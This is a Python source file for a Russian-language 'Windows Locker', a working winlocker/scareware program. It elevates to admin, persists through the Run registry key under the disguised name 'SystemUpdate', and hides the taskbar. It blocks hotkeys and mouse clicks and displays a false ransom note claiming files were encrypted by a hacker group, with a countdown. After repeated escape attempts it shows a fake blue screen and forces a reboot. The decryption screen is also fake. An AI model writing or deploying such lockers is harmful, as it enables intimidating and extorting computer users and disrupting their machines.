# ============================================================
# WINDOWS LOCKER (Admin Prompt Edition)
# 
# ТРЕБОВАНИЯ: pip install pywin32 pillow keyboard
# ============================================================

import tkinter as tk
from tkinter import messagebox
import win32gui
import win32con
import win32api
import ctypes
import time
import threading
import random
import os
import sys
import winreg
import subprocess
import winsound
import json

try:
    import keyboard
    HAS_KEYBOARD = True
except ImportError:
    HAS_KEYBOARD = False

try:
    from PIL import Image, ImageTk
    HAS_PIL = True
except ImportError:
    HAS_PIL = False

# ==================== КОНФИГУРАЦИЯ ====================
PASSWORD = "попкорм" 
AUDIO_FILE = "voice.wav"
STATE_FILE = os.path.join(os.environ['TEMP'], "locker_state.json")

BASE_DIR = os.path.dirname(os.path.abspath(sys.argv[0]))

# Цвета
BG_COLOR = "#000000"      
TEXT_COLOR = "#A020F0"    
BORDER_COLOR = "#A020F0"  
WHITE_COLOR = "#FFFFFF"   

DEATH_ASCII = """
⠀⠀⣿⠲⠤⣀⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⣸⡏⠀⠀⠀⠉⠳⢄⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⣿⠀⠀⠀⠀⠀⠀⠀⠉⠲⣄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⢰⡏⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠙⠲⣄⠀⠀⠀⡰⠋⢙⣿⣦⡀⠀⠀⠀⠀⠀
⠸⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣙⣦⣮⣤⡀⣸⣿⣿⣿⣆⠀⠀⠀⠀
⠀⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣼⣿⣿⣿⣿⠀⣿⢟⣫⠟⠋⠀⠀⠀⠀
⠀⠃⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢠⣿⣿⣿⣿⣿⣷⣷⣿⡁⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢸⣿⢸⣿⣿⣧⣿⣿⣆⠙⢆⡀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢾⣿⣤⣿⣿⣿⡟⠹⣿⣿⣿⣿⣷⡀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢸⣿⣿⣿⣿⣿⣧⣴⣿⣿⣿⣿⠏⢧⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣼⢻⣿⣿⣿⣿⣿⣿⣿⣿⣿⡟⠀⠈⢳⡀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢠⡏⣸⣿⣿⣿⣿⣿⣿⣿⣿⣿⠃⠀⠀⠀⢳
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣸⢀⣿⣿⣿⣿⣿⣿⣿⣿⣿⡇⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⡇⠸⣿⣿⣿⣿⣿⣿⣿⣿⠏⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⡇⠀⣿⣿⣿⣿⣿⣿⣿⣿⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢠⡇⢠⣿⣿⣿⣿⣿⣿⣿⣿⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢸⠃⢸⣿⣿⣿⣿⣿⣿⣿⣿⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢸⣼⢸⣿⣿⣿⣿⣿⣿⣿⣿⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣾⣿⢸⣿⣿⣿⣿⣿⣿⣿⣿⡄⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣸⣿⣿⣾⣿⣿⣿⣿⣿⣿⣿⣿⡇⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⣠⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣇⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⢀⣴⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠛⠻⠿⣿⣿⣿⡿⠿⠿⠿⠿⠿⢿⣿⣿⠏
"""

TEXT_MAIN = """Увы Вы подписались масштабной хакерской атаке и теперь ваш компьютер заражен 
и все файлы на нем зашифрованы хакерской группировкой Varpon. После действия 
операции по его расшифровке, вы сможете использовать ваш компьютер 
и прилегающие к нему устройства в целях их законной эксплуатации 
и пригодности. 
Все данные под надежной информацией под возможность восстановления 
за @DedMorozXyesos"""

TEXT_BSOD = """Your PC ran into a problem and needs to restart. We're just collecting some error info, and then we'll restart for you.

20% complete

For more information on this issue and possible fixes, visit https://www.windows.com/stopcode

If you call a support person, give them this info:
Stop code: CRITICAL_PROCESS_DIED"""
# =====================================================

def load_state():
    try:
        if os.path.exists(STATE_FILE): os.remove(STATE_FILE)
    except: pass
    return {"end_time": time.time() + 24 * 60 * 60, "bypass_attempts": 0}

def save_state(state):
    try:
        with open(STATE_FILE, "w") as f:
            json.dump(state, f)
    except: pass

def add_to_startup():
    try:
        if getattr(sys, 'frozen', False):
            exe_path = sys.executable
        else:
            exe_path = sys.executable.replace("python.exe", "pythonw.exe")
            exe_path = f'"{exe_path}" "{os.path.abspath(sys.argv[0])}"'
            
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(key, "SystemUpdate", 0, winreg.REG_SZ, exe_path)
        winreg.CloseKey(key)
    except: pass

def remove_from_startup():
    try:
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
        winreg.DeleteValue(key, "SystemUpdate")
        winreg.CloseKey(key)
    except: pass
    try:
        if os.path.exists(STATE_FILE): os.remove(STATE_FILE)
    except: pass

def hide_taskbar():
    hwnd = win32gui.FindWindow("Shell_TrayWnd", None)
    if hwnd: win32gui.ShowWindow(hwnd, win32con.SW_HIDE)
    return hwnd

def play_system_sounds():
    try:
        winsound.MessageBeep(winsound.MB_ICONHAND)
        time.sleep(1)
        winsound.Beep(150, 1000) 
        winsound.Beep(3000, 200) 
    except: pass

def play_voice():
    try:
        audio_path = os.path.join(BASE_DIR, AUDIO_FILE)
        if os.path.exists(audio_path):
            winsound.PlaySound(audio_path, winsound.SND_FILENAME | winsound.SND_ASYNC)
    except: pass

class LockerApp:
    def __init__(self, root):
        self.root = root
        self.root.title("SYSTEM ERROR")
        self.root.attributes("-fullscreen", True)
        self.root.attributes("-topmost", True)
        self.root.configure(bg=BG_COLOR)
        self.root.protocol("WM_DELETE_WINDOW", self.trigger_bypass)
        
        self.root.bind("<Alt-F4>", self.trigger_bypass_event)
        
        self.state = load_state()
        
        if HAS_KEYBOARD:
            try:
                keyboard.add_hotkey('alt+f4', lambda: self.trigger_bypass())
                keyboard.add_hotkey('win+d', lambda: self.trigger_bypass())
                keyboard.add_hotkey('alt+tab', lambda: self.trigger_bypass())
            except: pass
        
        self.taskbar_hwnd = hide_taskbar()
        
        threading.Thread(target=play_system_sounds, daemon=True).start()
        play_voice()
        
        self.running = True
        self.rotation_angle = 0
        self.rotation_speed = 10
        
        self.play_animation()

    def trigger_bypass_event(self, event):
        self.trigger_bypass()
        return "break"

    def trigger_bypass(self):
        self.state["bypass_attempts"] += 1
        save_state(self.state)
        try: self.update_attempts_label()
        except: pass
        
        if self.state["bypass_attempts"] >= 5:
            self.show_bsod()
        else:
            top = tk.Toplevel(self.root)
            top.attributes("-topmost", True)
            top.overrideredirect(True)
            top.configure(bg=BG_COLOR)
            top.geometry(f"500x150+{self.root.winfo_screenwidth()//2 - 250}+{self.root.winfo_screenheight()//2 - 75}")
            
            frame = tk.Frame(top, bg=BG_COLOR, highlightbackground=BORDER_COLOR, highlightthickness=2)
            frame.pack(fill="both", expand=True)

            tk.Label(frame, text="ПОПЫТКА ОБХОДА ВИНЛОКЕРА!", fg=TEXT_COLOR, bg=BG_COLOR, font=("Arial", 18, "bold")).pack(pady=20)
            tk.Label(frame, text=f"Осталось попыток: {5 - self.state['bypass_attempts']}", fg=TEXT_COLOR, bg=BG_COLOR, font=("Arial", 14)).pack()
            
            self.root.after(2000, top.destroy)

    def show_bsod(self):
        remove_from_startup()
        
        if HAS_KEYBOARD:
            try: keyboard.unhook_all()
            except: pass
            
        bsod = tk.Toplevel(self.root)
        bsod.attributes("-fullscreen", True)
        bsod.attributes("-topmost", True)
        bsod.configure(bg="#0078D7") 
        bsod.protocol("WM_DELETE_WINDOW", lambda: None) 
        tk.Label(bsod, text=":(", fg="white", bg="#0078D7", font=("Segoe UI", 80)).pack(anchor="w", padx=100, pady=(150, 20))
        tk.Label(bsod, text=TEXT_BSOD, fg="white", bg="#0078D7", font=("Segoe UI", 20), justify="left").pack(anchor="w", padx=100)
        
        self.root.after(5000, lambda: os.system("shutdown /r /t 0"))

    def play_animation(self):
        for w in self.root.winfo_children(): w.destroy()
        tk.Label(self.root, text=DEATH_ASCII, fg=TEXT_COLOR, bg=BG_COLOR, font=("Consolas", 20, "bold")).pack(pady=50)
        self.root.after(2000, self.show_password_menu)

    def show_password_menu(self):
        for w in self.root.winfo_children(): w.destroy()
        self.root.configure(bg=BG_COLOR)
        
        canvas = tk.Canvas(self.root, width=100, height=100, bg=BG_COLOR, highlightthickness=0)
        canvas.place(x=70, y=70)
        
        if HAS_PIL:
            try:
                for f in os.listdir(BASE_DIR):
                    if f.endswith(('.py', '.mp3', '.wav', '.json', '.txt', '.exe', '.dll', '.bat')):
                        continue
                    try:
                        img = Image.open(os.path.join(BASE_DIR, f)).resize((80, 80), Image.Resampling.LANCZOS)
                        self.original_image = img
                        self.corner_image = ImageTk.PhotoImage(img)
                        canvas.create_image(50, 50, image=self.corner_image)
                        self.animate_rotation(canvas)
                        break
                    except: pass
            except: pass

        center_frame = tk.Frame(self.root, bg=BG_COLOR)
        center_frame.place(relx=0.5, rely=0.5, anchor="center")

        main_border = tk.Frame(center_frame, bg="#333333", highlightbackground=BORDER_COLOR, highlightthickness=2)
        main_border.pack()

        title_label = tk.Label(main_border, text="Ваши файлы зашифрованы!", fg=WHITE_COLOR, bg=BG_COLOR, font=("Arial", 20, "bold"))
        title_label.pack(pady=10)

        text_frame = tk.Frame(main_border, bg=BG_COLOR, bd=1, relief="solid")
        text_frame.pack(padx=20, pady=10, fill="x")
        
        tk.Label(text_frame, text=TEXT_MAIN, fg=TEXT_COLOR, bg=BG_COLOR, font=("Arial", 12), justify="left").pack(padx=10, pady=10)

        input_frame = tk.Frame(main_border, bg=BG_COLOR, bd=1, relief="solid")
        input_frame.pack(padx=20, pady=10, fill="x")

        tk.Label(input_frame, text="Введите код для продолжения:", fg=WHITE_COLOR, bg=BG_COLOR, font=("Arial", 14, "bold")).pack(pady=5)
        
        self.entry = tk.Entry(input_frame, show="*", width=40, font=("Arial", 14), bg="#000000", fg=TEXT_COLOR, insertbackground=TEXT_COLOR, relief="flat")
        self.entry.pack(pady=5, padx=10)

        btn = tk.Button(input_frame, text="Enter [Ввод]", command=self.check_password, bg="#333333", fg=WHITE_COLOR, font=("Arial", 12), activebackground=TEXT_COLOR, activeforeground=BG_COLOR, relief="flat")
        btn.pack(pady=5)

        info_frame = tk.Frame(center_frame, bg=BG_COLOR)
        info_frame.pack(pady=10)
        
        self.time_label = tk.Label(info_frame, text="", fg=TEXT_COLOR, bg=BG_COLOR, font=("Arial", 10))
        self.time_label.pack()
        self.attempts_label = tk.Label(info_frame, text="", fg=TEXT_COLOR, bg=BG_COLOR, font=("Arial", 10))
        self.attempts_label.pack()

        self.update_timer()
        self.update_attempts_label()

        self.create_vignette()
        threading.Thread(target=self.block_clicks, daemon=True).start()

    def update_attempts_label(self):
        try: self.attempts_label.config(text=f"Попытки обхода: {self.state['bypass_attempts']} / 5")
        except: pass

    def animate_rotation(self, canvas):
        if not hasattr(self, 'corner_image') or not self.running: return
        try:
            canvas.delete("all")
            rotated = self.original_image.rotate(self.rotation_angle, resample=Image.Resampling.BICUBIC, expand=False)
            self.corner_image = ImageTk.PhotoImage(rotated)
            canvas.create_image(50, 50, image=self.corner_image)
            self.rotation_angle = (self.rotation_angle + self.rotation_speed) % 360
            self.root.after(50, lambda: self.animate_rotation(canvas))
        except: pass

    def block_clicks(self):
        time.sleep(1)
        while self.running:
            try:
                if win32api.GetAsyncKeyState(0x01) & 0x8000:
                    x, y = win32api.GetCursorPos()
                    win32api.mouse_event(win32con.MOUSEEVENTF_LEFTUP, 0, 0, 0, 0)
                time.sleep(0.1)
            except: pass

    def create_vignette(self):
        w, h = self.root.winfo_screenwidth(), self.root.winfo_screenheight()
        tk.Frame(self.root, bg="black").place(x=0, y=0, width=w, height=60)
        tk.Frame(self.root, bg="black").place(x=0, y=h-60, width=w, height=60)
        tk.Frame(self.root, bg="black").place(x=0, y=0, width=60, height=h)
        tk.Frame(self.root, bg="black").place(x=w-60, y=0, width=60, height=h)

    def update_timer(self):
        now = time.time()
        remaining = max(0, int(self.state["end_time"] - now))
        if remaining <= 0:
            self.time_label.config(text="ВРЕМЯ ВЫШЛО")
            return
        h, m, s = remaining // 3600, (remaining % 3600) // 60, remaining % 60
        self.time_label.config(text=f"До уничтожения: {h:02d}:{m:02d}:{s:02d}")
        self.root.after(1000, self.update_timer)

    def check_password(self):
        if self.entry.get() == PASSWORD:
            self.show_fake_decryption()
        else:
            self.trigger_bypass()

    def show_fake_decryption(self):
        for w in self.root.winfo_children(): w.destroy()
        self.root.configure(bg="#000000") 
        
        tk.Label(self.root, text="DECRYPTING FILES... DO NOT TURN OFF YOUR PC", fg=TEXT_COLOR, bg="#000000", font=("Consolas", 18, "bold")).pack(pady=30)
        
        self.decrypt_console = tk.Text(self.root, bg="black", fg=TEXT_COLOR, font=("Consolas", 10), bd=0, highlightthickness=0)
        self.decrypt_console.pack(fill="both", expand=True, padx=100, pady=10)
        self.decrypt_console.config(state="disabled")
        
        self.progress_label = tk.Label(self.root, text="Decrypting: 0%", fg=TEXT_COLOR, bg="#000000", font=("Consolas", 12, "bold"))
        self.progress_label.pack(pady=20)
        
        threading.Thread(target=self.fake_decryption_process, daemon=True).start()

    def fake_decryption_process(self):
        fake_files = [
            "C:\\Users\\User\\Documents\\passwords.txt",
            "C:\\Users\\User\\Desktop\\photos.zip",
            "C:\\Windows\\System32\\config\\SAM",
            "C:\\Users\\User\\AppData\\Local\\Google\\Chrome\\User Data\\Default\\Login Data",
            "C:\\Users\\User\\Pictures\\family.jpg",
            "C:\\Users\\User\\Videos\\video.mp4",
            "C:\\Users\\User\\Documents\\work.docx",
            "C:\\Windows\\System32\\drivers\\etc\\hosts",
            "C:\\Users\\User\\Downloads\\music.mp3",
            "C:\\Program Files\\Steam\\steamapps\\common\\game.exe"
        ]
        
        total_steps = 200
        for i in range(total_steps):
            time.sleep(0.1) 
            
            progress_percent = int((i / total_steps) * 100)
            self.progress_label.config(text=f"Decrypting: {progress_percent}%")
            
            if i % 3 == 0:
                file_name = random.choice(fake_files)
                log_line = f"[+] Decrypted: {file_name} ({random.randint(100, 9999)} KB)\n"
                try:
                    self.decrypt_console.config(state="normal")
                    self.decrypt_console.insert("end", log_line)
                    self.decrypt_console.see("end")
                    self.decrypt_console.config(state="disabled")
                except: pass
        
        self.progress_label.config(text="Decryption complete: 100%", fg="#00FF00")
        time.sleep(3)
        
        if HAS_KEYBOARD:
            try: keyboard.unhook_all()
            except: pass
        if self.taskbar_hwnd: win32gui.ShowWindow(self.taskbar_hwnd, win32con.SW_SHOW)
        remove_from_startup() 
        self.running = False
        self.root.destroy()

if __name__ == "__main__":
    # --- ПРОВЕРКА ПРАВ АДМИНИСТРАТОРА ---
    try:
        is_admin = ctypes.windll.shell32.IsUserAnAdmin()
    except:
        is_admin = False

    if not is_admin:
        # Если не админ - перезапускаем скрипт с правами админа
        script_path = os.path.abspath(sys.argv[0])
        ctypes.windll.shell32.ShellExecuteW(None, "runas", sys.executable, f'"{script_path}"', None, 1)
        sys.exit()
    
    # Если мы дошли сюда, значит мы уже с правами админа
    add_to_startup() 
    
    root = tk.Tk()
    app = LockerApp(root)
    root.mainloop()